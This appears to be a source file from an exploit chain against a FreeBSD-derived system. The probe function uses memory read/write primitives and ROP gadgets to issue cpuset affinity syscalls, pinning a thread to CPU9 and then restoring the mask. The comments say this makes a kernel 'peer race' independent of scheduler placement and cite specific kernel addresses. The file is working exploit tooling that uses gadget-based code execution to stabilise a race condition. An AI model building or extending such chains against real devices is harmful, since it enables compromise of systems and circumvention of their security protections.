// probe116 — can an unprivileged thread restrict its own affinity?
//
// cpuset_setaffinity has a privileged and an unprivileged path: when the
// cred-bit check at 0x80a4c72d fails it falls through to 0x80a4c968 ->
// 0x807aec90(proc->p_cpusetid, 4, mask, 0), the standard "set own cpuset"
// route. If this returns 0, each thread can pin itself to a chosen CPU
// (allowed set is 9,11,13,14,15) and the peer race no longer depends on
// scheduler placement.
//
// Sequence: set affinity to CPU9 only, read it back, then restore the
// original mask (00 ea .. = CPUs 9,11,13,14,15).
function poc_run() {
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mask = m(16);
  const out = m(16);
  const orig = m(16);
  write8(orig + 1, 0xea); // CPUs 9,11,13,14,15

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const rawSet = (tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 488,
        t.pop_rdi, 3,
        t.pop_rsi, 1,
        t.pop_rdx, -1,
        t.pop_rcx, 16,
        t.pop_r8, mask,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self, t.store_rax,
      ],
      tag,
    });
  };
  const rawGet = (tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 487,
        t.pop_rdi, 3,
        t.pop_rsi, 1,
        t.pop_rdx, -1,
        t.pop_rcx, 16,
        t.pop_r8, out,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self, t.store_rax,
      ],
      tag,
    });
  };

  write8(mask + 1, 0x02); // CPU9 only
  rawSet('set_cpu9');
  rawGet('get_after');

  // restore the original allowed set
  for (let i = 0; i < 16; i++) write8(mask + i, i === 1 ? 0xea : 0);
  rawSet('restore');
  rawGet('get_restore');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  globalThis.PROBE_OUTPUTS = [
    { tag: 'mask', addr: mask, length: 16 },
    { tag: 'out', addr: out, length: 16 },
  ];
  return calls;
}
